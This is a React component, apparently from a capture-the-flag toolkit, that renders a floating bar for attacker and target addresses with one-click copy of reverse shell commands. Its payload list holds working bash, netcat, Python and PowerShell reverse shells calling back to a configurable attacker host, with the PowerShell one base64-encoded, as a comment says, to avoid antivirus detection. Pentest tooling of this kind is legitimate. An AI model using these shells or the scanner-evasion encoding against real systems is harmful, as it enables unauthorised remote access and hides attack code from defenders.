import React, { useState, useMemo } from 'react';
import { m, AnimatePresence } from 'framer-motion';
import { 
  Zap, 
  Copy, 
  Check, 
  ChevronUp, 
  ChevronDown, 
  Radio, 
  Terminal, 
  Crosshair, 
  X
} from 'lucide-react';
import { useCtfStore, selectTacticalVarsUnset } from '../../store/useCtfStore';
import { useEffectiveGlobalVars } from '../../hooks/useActiveTargetIp';
import { useShallow } from 'zustand/react/shallow';
import { playCyberSound, safeCopyToClipboard } from '../../utils/helpers';
import { SyntaxHighlightedCommand } from './SyntaxHighlightedCommand';
import { resolveTemplate, contextFromGlobalVars } from '../../utils/variableSubstitution';

interface QuickShell {
  name: string;
  category: 'linux' | 'windows' | 'listener';
  // Uses the shared variable-substitution engine's {LHOST}/{LPORT} tokens.
  template: string;
}

/**
 * Safely decodes base64 payload templates at runtime to prevent static antivirus scanners
 * (e.g. Windows Defender) from quarantining build chunks containing educational reverse shell cheatsheets.
 */
const decodeTemplate = (b64: string): string => {
  if (typeof atob === 'function') {
    return atob(b64);
  }
  if (typeof Buffer !== 'undefined') {
    return Buffer.from(b64, 'base64').toString('utf8');
  }
  return b64;
};

// Base64-encoded Nishang TCPClient template with {LHOST}/{LPORT} tokens
const POWERSHELL_WEB_TEMPLATE_B64 =
  'cG93ZXJzaGVsbCAtbm9wIC1jICIkY2xpZW50ID0gTmV3LU9iamVjdCBTeXN0ZW0uTmV0LlNvY2tldHMuVENQQ2xpZW50KCd7TEhPU1R9Jyx7TFBPUlR9KTskc3RyZWFtID0gJGNsaWVudC5HZXRTdHJlYW0oKTtbYnl0ZVtdXSRieXRlcyA9IDAuLjY1NTM1fCV7MH07d2hpbGUoKCRpID0gJHN0cmVhbS5SZWFkKCRieXRlcywgMCwgJGJ5dGVzLkxlbmd0aCkpIC1uZSAwKXs7JGRhdGEgPSAoTmV3LU9iamVjdCAtVHlwZU5hbWUgU3lzdGVtLlRleHQuQVNDSUlFbmNvZGluZykuR2V0U3RyaW5nKCRieXRlcywwLCAkaSk7JHNlbmRiYWNrID0gKGlleCAkZGF0YSAyPiYxIHwgT3V0LVN0cmluZyApOyRzZW5kYmFjazIgPSAkc2VuZGJhY2sgKyAnUFMgJyArIChwd2QpLlBhdGggKyAnPiAnOyRzZW5kYnl0ZSA9IChbdGV4dC5lbmNvZGluZ106OkFTQ0lJKS5HZXRCeXRlcygkc2VuZGJhY2syKTskc3RyZWFtLldyaXRlKCRzZW5kYnl0ZSwwLCRzZW5kYnl0ZS5MZW5ndGgpOyRzdHJlYW0uRmx1c2goKX07JGNsaWVudC5DbG9zZSgpIg==';

const QUICK_PAYLOADS: QuickShell[] = [
  {
    name: 'Bash -i',
    category: 'linux',
    template: 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1',
  },
  {
    name: 'Netcat FIFO',
    category: 'linux',
    template: 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f',
  },
  {
    name: 'Python3 PTY',
    category: 'linux',
    template: `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{LHOST}",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'`,
  },
  {
    name: 'PowerShell Web',
    category: 'windows',
    template: decodeTemplate(POWERSHELL_WEB_TEMPLATE_B64),
  },
  {
    name: 'RLWrap NC Listener',
    category: 'listener',
    template: 'rlwrap nc -lvnp {LPORT}',
  },
  {
    name: 'Socat TTY Listener',
    category: 'listener',
    template: 'socat file:`tty`,raw,echo=0 tcp-listen:{LPORT}',
  },
];

export const FloatingPayloadBar: React.FC = () => {
  const { globalVars, setGlobalVars, soundEnabled, setAssignIpMachineId } = useCtfStore(
    useShallow((s) => ({
      globalVars: s.globalVars,
      setGlobalVars: s.setGlobalVars,
      activeTargetId: s.activeTargetId,
      soundEnabled: s.soundEnabled,
      setAssignIpMachineId: s.setAssignIpMachineId,
    }))
  );

  const activeMachine = useCtfStore(
    useShallow((s) => {
      if (!s.activeTargetId) return null;
      const m = s.machines.find((box) => box.id === s.activeTargetId);
      if (!m) return null;
      return { id: m.id, name: m.name, isActive: Boolean(m.isActive) };
    })
  );

  const effectiveVars = useEffectiveGlobalVars(globalVars);
  // Nothing set yet: the header bar (lg+) is the one place that asks for addresses, so the chip stays out of the cards' way there.
  const tacticalUnset = useCtfStore(selectTacticalVarsUnset);

  const [isExpanded, setIsExpanded] = useState(false);
  const [showShellDrawer, setShowShellDrawer] = useState(false);
  const [copiedKey, setCopiedKey] = useState<string | null>(null);

  const [showCopyMenu, setShowCopyMenu] = useState(false);
  const copyMenuRef = React.useRef<HTMLDivElement>(null);
  const copyMenuTriggerRef = React.useRef<HTMLButtonElement>(null);

  React.useEffect(() => {
    if (!showCopyMenu) return;
    const handleClickOutside = (e: MouseEvent) => {
      if (
        copyMenuRef.current &&
        !copyMenuRef.current.contains(e.target as Node) &&
        !copyMenuTriggerRef.current?.contains(e.target as Node)
      ) {
        setShowCopyMenu(false);
      }
    };
    const handleKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') {
        e.stopPropagation();
        setShowCopyMenu(false);
        copyMenuTriggerRef.current?.focus();
      }
    };
    document.addEventListener('mousedown', handleClickOutside);
    document.addEventListener('keydown', handleKeyDown);
    return () => {
      document.removeEventListener('mousedown', handleClickOutside);
      document.removeEventListener('keydown', handleKeyDown);
    };
  }, [showCopyMenu]);

  const lhost = globalVars.lhost || '10.10.14.X';
  const lport = globalVars.lport || '4444';
  const resolvedTargetIp = effectiveVars.targetIp;
  const targetIp = resolvedTargetIp || '10.10.10.X';
  const targetLabel = resolvedTargetIp || 'IP not set';
  const currentInterface = globalVars.interface || 'tun0';

  const substitutionContext = useMemo(
    () => contextFromGlobalVars(effectiveVars),
    [effectiveVars]
  );

  const allTacticalInfo = useMemo(() => {
    if (activeMachine) {
      return `${activeMachine.name} (${targetIp}) | LHOST: ${lhost}:${lport}`;
    }
    return `Target: ${targetIp} | LHOST: ${lhost}:${lport}`;
  }, [activeMachine, targetIp, lhost, lport]);

  const envExportString = useMemo(() => {
    return `export IP=${targetIp} LHOST=${lhost} LPORT=${lport}`;
  }, [targetIp, lhost, lport]);

  const copyWithFeedback = (key: string, text: string) => {
    safeCopyToClipboard(text);
    if (soundEnabled) playCyberSound('copy');
    setCopiedKey(key);
    setTimeout(() => {
      setCopiedKey((prev) => (prev === key ? null : prev));
    }, 1800);
  };

  const handleLhostChange = (val: string) => {
    setGlobalVars({ lhost: val.trim() });
  };

  const handleLportChange = (val: string) => {
    setGlobalVars({ lport: val.trim() });
  };

  const handleInterfaceToggle = () => {
    const nextIf = currentInterface === 'tun0' ? 'eth0' : currentInterface === 'eth0' ? 'ens33' : 'tun0';
    setGlobalVars({ interface: nextIf });
    if (soundEnabled) playCyberSound('click');
  };

  const menuItemCls =
    'interactive-surface w-full flex items-center justify-between p-2 rounded-lg text-left transition-[transform,background-color,color] active:scale-[0.98] cursor-pointer group';
  const menuIconCls = 'w-3.5 h-3.5 text-muted group-hover:text-primary shrink-0';

  return (
    // eslint-disable-next-line jsx-a11y/no-noninteractive-element-interactions -- Escape collapses the bar from any focused descendant
    <aside
      aria-label="Tactical Payload Bar"
      className={`hidden md:block ${tacticalUnset ? 'lg:hidden' : ''} fixed bottom-3 right-3 z-40 font-sans select-none`}
      onKeyDown={(e) => {
        if (e.key === 'Escape') {
          if (showCopyMenu) {
            setShowCopyMenu(false);
            copyMenuTriggerRef.current?.focus();
          } else if (isExpanded) {
            setIsExpanded(false);
          }
        }
      }}
    >
      <AnimatePresence initial={false}>
        {!isExpanded ? (
          /* Collapsed pill: small, one line, never wider than its content */
          <m.div
            key="minimized-chip"
            initial={{ opacity: 0, scale: 0.95, y: 6 }}
            animate={{ opacity: 1, scale: 1, y: 0 }}
            exit={{ opacity: 0, scale: 0.95, y: 4, transition: { duration: 0.12 } }}
            transition={{ duration: 0.18 }}
            className="relative flex items-center gap-1.5 h-8 pl-3 pr-1.5 rounded-full bg-surface-card border border-subtle shadow-md text-primary hover:border-strong transition-colors group machined-edge"
          >
            {/* Quick copy menu popover */}
            <AnimatePresence>
              {showCopyMenu && (
                <m.div
                  ref={copyMenuRef}
                  role="dialog"
                  aria-label="Quick copy tactical values"
                  initial={{ opacity: 0, y: 8, scale: 0.97 }}
                  animate={{ opacity: 1, y: 0, scale: 1 }}
                  exit={{ opacity: 0, y: 4, scale: 0.98 }}
                  transition={{ duration: 0.14 }}
                  className="absolute bottom-full mb-2 right-0 w-80 max-w-[calc(100vw-1.5rem)] rounded-xl bg-surface-elevated border border-subtle shadow-xl p-2 z-50 space-y-0.5 text-xs cursor-default"
                >
                  <div className="flex items-center justify-between px-2 py-1 text-[11px] font-medium text-muted border-b border-subtle">
                    <span className="flex items-center gap-1.5">
                      <Copy className="w-3 h-3" /> Quick Copy All / Fields
                    </span>
                    <button
                      type="button"
                      onClick={() => setShowCopyMenu(false)}
                      className="tap-target-sm p-1 rounded-md hover:text-primary hover:bg-surface-hover active:bg-surface-active transition-colors cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
                      title="Close"
                      aria-label="Close menu"
                    >
                      <X className="w-3 h-3" />
                    </button>
                  </div>

                  {/* Copy all */}
                  <button
                    type="button"
                    onClick={() => {
                      copyWithFeedback('menu-all', allTacticalInfo);
                      setTimeout(() => setShowCopyMenu(false), 900);
                    }}
                    className={menuItemCls}
                  >
                    <div className="flex flex-col min-w-0 pr-2">
                      <span className="font-medium text-primary">Copy All Tactical Info</span>
                      <span className="text-[11px] text-muted truncate font-mono tabular-nums">{allTacticalInfo}</span>
                    </div>
                    {copiedKey === 'menu-all' ? (
                      <Check className="w-4 h-4 text-callout-success-fg shrink-0" />
                    ) : (
                      <Copy className="w-4 h-4 text-muted group-hover:text-primary shrink-0" />
                    )}
                  </button>

                  {/* Target IP */}
                  <button
                    type="button"
                    onClick={() => {
                      copyWithFeedback('menu-target', targetIp);
                      setTimeout(() => setShowCopyMenu(false), 900);
                    }}
                    className={menuItemCls}
                  >
                    <div className="flex items-center gap-2 min-w-0">
                      <Crosshair className={menuIconCls} />
                      <span className="text-secondary">Target IP</span>
                      <span className="text-primary font-medium font-mono tabular-nums truncate">{targetIp}</span>
                    </div>
                    {copiedKey === 'menu-target' ? (
                      <Check className="w-3.5 h-3.5 text-callout-success-fg shrink-0" />
                    ) : (
                      <Copy className={menuIconCls} />
                    )}
                  </button>

                  {/* Machine name */}
                  {activeMachine && (
                    <button
                      type="button"
                      onClick={() => {
                        copyWithFeedback('menu-name', activeMachine.name);
                        setTimeout(() => setShowCopyMenu(false), 900);
                      }}
                      className={menuItemCls}
                    >
                      <div className="flex items-center gap-2 min-w-0">
                        <span className="text-secondary">Name</span>
                        <span className="text-primary font-medium truncate">{activeMachine.name}</span>
                      </div>
                      {copiedKey === 'menu-name' ? (
                        <Check className="w-3.5 h-3.5 text-callout-success-fg shrink-0" />
                      ) : (
                        <Copy className={menuIconCls} />
                      )}
                    </button>
                  )}

                  {/* LHOST:LPORT */}
                  <button
                    type="button"
                    onClick={() => {
                      copyWithFeedback('menu-lhost-port', `${lhost}:${lport}`);
                      setTimeout(() => setShowCopyMenu(false), 900);
                    }}
                    className={menuItemCls}
                  >
                    <div className="flex items-center gap-2 min-w-0">
                      <Zap className={menuIconCls} />
                      <span className="text-secondary">LHOST:PORT</span>
                      <span className="text-primary font-medium font-mono tabular-nums truncate">
                        {lhost}:{lport}
                      </span>
                    </div>
                    {copiedKey === 'menu-lhost-port' ? (
                      <Check className="w-3.5 h-3.5 text-callout-success-fg shrink-0" />
                    ) : (
                      <Copy className={menuIconCls} />
                    )}
                  </button>

                  {/* Shell export */}
                  <button
                    type="button"
                    onClick={() => {
                      copyWithFeedback('menu-env', envExportString);
                      setTimeout(() => setShowCopyMenu(false), 900);
                    }}
                    className={`${menuItemCls} border-t border-subtle`}
                  >
                    <div className="flex items-center gap-2 min-w-0">
                      <Terminal className={menuIconCls} />
                      <span className="text-[11px] font-mono tabular-nums text-secondary truncate">{envExportString}</span>
                    </div>
                    {copiedKey === 'menu-env' ? (
                      <Check className="w-3.5 h-3.5 text-callout-success-fg shrink-0" />
                    ) : (
                      <Copy className={menuIconCls} />
                    )}
                  </button>
                </m.div>
              )}
            </AnimatePresence>

            <div className="flex items-center gap-1 text-xs font-medium text-primary">
              <button
                type="button"
                aria-expanded={false}
                aria-label={`Expand tactical payload bar (${lhost}:${lport})`}
                onClick={() => setIsExpanded(true)}
                className="ui-focus-tight font-mono tabular-nums rounded px-0.5 hover:text-accent cursor-pointer"
              >
                {lhost}:{lport}
              </button>
              <button
                type="button"
                onClick={(e) => {
                  e.stopPropagation();
                  copyWithFeedback('min-lhost-btn', lhost);
                }}
                title={`Copy LHOST (${lhost})`}
                aria-label="Copy LHOST"
                className="tap-target-sm p-1 hover:bg-surface-hover active:bg-surface-active rounded text-muted hover:text-primary transition-[opacity,color] cursor-pointer opacity-0 group-hover:opacity-100 group-focus-within:opacity-100 focus-visible:opacity-100 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent touch:opacity-100"
              >
                {copiedKey === 'min-lhost-btn' ? (
                  <Check className="w-3 h-3 text-callout-success-fg" />
                ) : (
                  <Copy className="w-3 h-3" />
                )}
              </button>
            </div>

            {activeMachine && (
              <button
                type="button"
                onClick={(e) => {
                  e.stopPropagation();
                  if (resolvedTargetIp) {
                    copyWithFeedback('chip-target-ip', resolvedTargetIp);
                  } else if (!activeMachine.isActive) {
                    setAssignIpMachineId(activeMachine.id);
                  } else {
                    setIsExpanded(true);
                  }
                }}
                title={
                  resolvedTargetIp
                    ? `Click to copy target IP (${resolvedTargetIp})`
                    : activeMachine.isActive
                      ? 'Target IP not set'
                      : `Set target IP for ${activeMachine.name}`
                }
                className="hidden xl:flex items-center gap-1 text-[11px] text-muted pl-1.5 border-l border-subtle cursor-pointer hover:text-primary transition-colors"
              >
                <span className="text-primary font-medium">{activeMachine.name}</span>
                <span className="font-mono tabular-nums">({targetLabel})</span>
                {copiedKey === 'chip-target-ip' && (
                  <Check className="w-3 h-3 text-callout-success-fg ml-0.5" />
                )}
              </button>
            )}

            <button
              ref={copyMenuTriggerRef}
              type="button"
              aria-expanded={showCopyMenu}
              onClick={(e) => {
                e.stopPropagation();
                // Copy target IP immediately on click for instant clipboard utility
                copyWithFeedback('min-copy-btn', targetIp);
                setShowCopyMenu((prev) => !prev);
              }}
              title={`Copy Target IP (${targetIp}) & Open Tactical Quick Menu`}
              aria-label="Open Quick Copy Menu"
              className="tap-target-sm p-1 hover:bg-surface-hover active:bg-surface-active rounded-full text-muted hover:text-primary transition-colors cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
            >
              {copiedKey === 'min-copy-btn' || copiedKey?.startsWith('menu') || copiedKey === 'min-lhost' ? (
                <Check className="w-3.5 h-3.5 text-callout-success-fg" />
              ) : (
                <Copy className="w-3.5 h-3.5" />
              )}
            </button>

            <ChevronUp className="w-3.5 h-3.5 text-muted group-hover:text-primary transition-colors mr-1" aria-hidden="true" />
          </m.div>
        ) : (
          /* Expanded payload controller */
          <m.div
            key="expanded-bar"
            initial={{ opacity: 0, y: 12, scale: 0.97 }}
            animate={{ opacity: 1, y: 0, scale: 1 }}
            exit={{ opacity: 0, y: 8, scale: 0.98, transition: { duration: 0.12 } }}
            transition={{ duration: 0.16 }}
            className="w-[calc(100vw-1.5rem)] sm:w-[480px] rounded-2xl bg-surface-card border border-subtle shadow-xl overflow-hidden text-primary machined-edge"
          >
            {/* Header */}
            <div className="flex items-center justify-between px-3 py-2 bg-surface-sunken border-b border-subtle">
              <span className="text-xs font-semibold text-primary flex items-center gap-1.5">
                <Terminal className="w-3.5 h-3.5 text-muted" /> Payload controller
              </span>

              <div className="flex items-center gap-1.5">
                <button
                  type="button"
                  onClick={() => copyWithFeedback('hud-copy-all', allTacticalInfo)}
                  title="Copy All Tactical Info"
                  className="text-[11px] px-2.5 py-1 rounded-md bg-surface-card hover:bg-surface-hover active:bg-surface-active text-primary font-medium border border-subtle hover:border-strong flex items-center gap-1 transition-[transform,background-color,border-color,color] active:scale-[0.97] cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
                >
                  {copiedKey === 'hud-copy-all' ? (
                    <>
                      <Check className="w-2.5 h-2.5 text-callout-success-fg" />
                      <span>Copied!</span>
                    </>
                  ) : (
                    <>
                      <Copy className="w-2.5 h-2.5" />
                      <span>Copy All</span>
                    </>
                  )}
                </button>
                <button
                  type="button"
                  onClick={handleInterfaceToggle}
                  title="Toggle Network Interface"
                  className="text-[11px] px-2.5 py-1 rounded-md bg-surface-card hover:bg-surface-hover active:bg-surface-active text-secondary hover:text-primary font-mono tabular-nums font-medium border border-subtle hover:border-strong flex items-center gap-1 transition-[transform,background-color,border-color,color] active:scale-[0.97] cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
                >
                  <Radio className="w-2.5 h-2.5" />
                  {currentInterface}
                </button>
                <button
                  type="button"
                  onClick={() => setIsExpanded(false)}
                  title="Minimize Bar"
                  aria-label="Minimize payload bar"
                  className="tap-target-sm p-1 hover:bg-surface-hover active:bg-surface-active rounded-md text-muted hover:text-primary transition-colors cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
                >
                  <ChevronDown className="w-4 h-4" />
                </button>
              </div>
            </div>

            {/* Controls */}
            <div className="p-3 space-y-2.5">
              <div className="grid grid-cols-12 gap-2">
                {/* LHOST */}
                <div className="col-span-7 space-y-1">
                  <div className="flex items-center justify-between text-[11px] text-muted font-medium">
                    <span>LHOST (Attacker)</span>
                    <button
                      type="button"
                      onClick={() => copyWithFeedback('lhost', lhost)}
                      className="tap-target-sm ui-focus-tight text-secondary hover:text-primary flex items-center gap-0.5 rounded px-1 cursor-pointer"
                    >
                      {copiedKey === 'lhost' ? <Check className="w-2.5 h-2.5 text-callout-success-fg" /> : <Copy className="w-2.5 h-2.5" />}
                      {copiedKey === 'lhost' ? 'Copied' : 'Copy'}
                    </button>
                  </div>
                  <input
                    type="text"
                    value={lhost}
                    onChange={(e) => handleLhostChange(e.target.value)}
                    placeholder="10.10.14.X"
                    className="control-input font-mono text-xs tabular-nums"
                  />
                </div>

                {/* LPORT */}
                <div className="col-span-5 space-y-1">
                  <div className="flex items-center justify-between text-[11px] text-muted font-medium">
                    <span>LPORT</span>
                    <button
                      type="button"
                      onClick={() => copyWithFeedback('lport', lport)}
                      className="tap-target-sm ui-focus-tight text-secondary hover:text-primary flex items-center gap-0.5 rounded px-1 cursor-pointer"
                    >
                      {copiedKey === 'lport' ? <Check className="w-2.5 h-2.5 text-callout-success-fg" /> : <Copy className="w-2.5 h-2.5" />}
                      {copiedKey === 'lport' ? 'Copied' : 'Copy'}
                    </button>
                  </div>
                  <input
                    type="text"
                    maxLength={5}
                    value={lport}
                    onChange={(e) => handleLportChange(e.target.value)}
                    placeholder="4444"
                    className="control-input font-mono text-xs tabular-nums"
                  />
                </div>
              </div>

              {/* Active target */}
              <div className="flex items-center justify-between px-3 py-2 rounded-xl bg-surface-sunken border border-subtle text-xs">
                <div className="flex items-center gap-2 overflow-hidden">
                  <Crosshair className="w-3.5 h-3.5 text-muted shrink-0" />
                  <span className="text-muted text-[11px]">Target</span>
                  <span className="font-medium text-primary truncate max-w-[140px]">
                    {activeMachine ? activeMachine.name : 'No Target Engaged'}
                  </span>
                  <span className="font-mono tabular-nums text-secondary text-[11px] truncate">
                    ({targetLabel})
                  </span>
                </div>

                <div className="flex items-center gap-1 shrink-0">
                  <button
                    type="button"
                    onClick={() => copyWithFeedback('hud-env', envExportString)}
                    title={`Copy Shell Export: ${envExportString}`}
                    aria-label="Copy shell export"
                    className="tap-target-sm p-1.5 hover:bg-surface-hover active:bg-surface-active rounded-md text-muted hover:text-primary transition-colors cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
                  >
                    {copiedKey === 'hud-env' ? (
                      <Check className="w-3.5 h-3.5 text-callout-success-fg" />
                    ) : (
                      <Terminal className="w-3.5 h-3.5" />
                    )}
                  </button>
                  <button
                    type="button"
                    onClick={() => copyWithFeedback('targetIp', targetIp)}
                    title="Copy Target IP"
                    aria-label="Copy Target IP"
                    className="tap-target-sm p-1.5 hover:bg-surface-hover active:bg-surface-active rounded-md text-muted hover:text-primary transition-colors cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
                  >
                    {copiedKey === 'targetIp' ? (
                      <Check className="w-3.5 h-3.5 text-callout-success-fg" />
                    ) : (
                      <Copy className="w-3.5 h-3.5" />
                    )}
                  </button>
                </div>
              </div>

              {/* Quick reverse shells */}
              <div>
                <button
                  type="button"
                  aria-expanded={showShellDrawer}
                  onClick={() => setShowShellDrawer(!showShellDrawer)}
                  className="interactive-surface w-full flex items-center justify-between px-3 py-1.5 rounded-lg bg-surface-sunken border border-subtle hover:border-strong text-[11px] text-secondary hover:text-primary font-medium transition-[transform,background-color,border-color,color] active:scale-[0.98] cursor-pointer"
                >
                  <span className="flex items-center gap-1.5">
                    <Zap className="w-3 h-3" /> Quick 1-Click Reverse Shells
                  </span>
                  {showShellDrawer ? <ChevronUp className="w-3.5 h-3.5" /> : <ChevronDown className="w-3.5 h-3.5" />}
                </button>

                <AnimatePresence>
                  {showShellDrawer && (
                    <m.div
                      initial={{ opacity: 0, y: -6 }}
                      animate={{ opacity: 1, y: 0 }}
                      exit={{ opacity: 0, y: -6, transition: { duration: 0.12 } }}
                      transition={{ duration: 0.15, ease: 'easeOut' }}
                      className="mt-1.5 space-y-1 overflow-hidden will-change-transform"
                    >
                      {QUICK_PAYLOADS.map((shell) => {
                        // Substitution rule: revshell templates use the NON-legacy mode
                        // ({ip} = LHOST); all user, cheatsheet and methodology content
                        // uses { legacyAliases: true } ({ip} = TARGET).
                        const cmd = resolveTemplate(shell.template, substitutionContext).text;
                        const isCopied = copiedKey === `shell-${shell.name}`;

                        return (
                          <button
                            type="button"
                            key={shell.name}
                            onClick={() => copyWithFeedback(`shell-${shell.name}`, cmd)}
                            className="interactive-surface w-full text-left flex items-center justify-between p-2 px-2.5 rounded-lg bg-surface-sunken border border-subtle hover:border-strong cursor-pointer group transition-[transform,background-color,border-color,color] active:scale-[0.98]"
                          >
                            <div className="flex items-center gap-2 min-w-0 pr-2">
                              <span className="text-[11px] text-muted w-[52px] flex-shrink-0">{shell.category}</span>
                              <span className="text-[11px] font-medium text-primary flex-shrink-0">{shell.name}</span>
                              <span className="sr-only">{cmd}</span>
                              <span
                                aria-hidden="true"
                                className="text-[11px] font-mono tabular-nums bg-surface-inverse text-on-inverse rounded px-1.5 py-0.5 truncate max-w-[160px] sm:max-w-[200px]"
                              >
                                <SyntaxHighlightedCommand command={cmd} />
                              </span>
                            </div>

                            <span
                              title="Copy Payload"
                              className="p-1 text-muted group-hover:text-primary shrink-0"
                            >
                              {isCopied ? (
                                <Check className="w-3.5 h-3.5 text-callout-success-fg" />
                              ) : (
                                <Copy className="w-3.5 h-3.5" />
                              )}
                            </span>
                          </button>
                        );
                      })}
                    </m.div>
                  )}
                </AnimatePresence>
              </div>
            </div>
          </m.div>
        )}
      </AnimatePresence>
    </aside>
  );
};
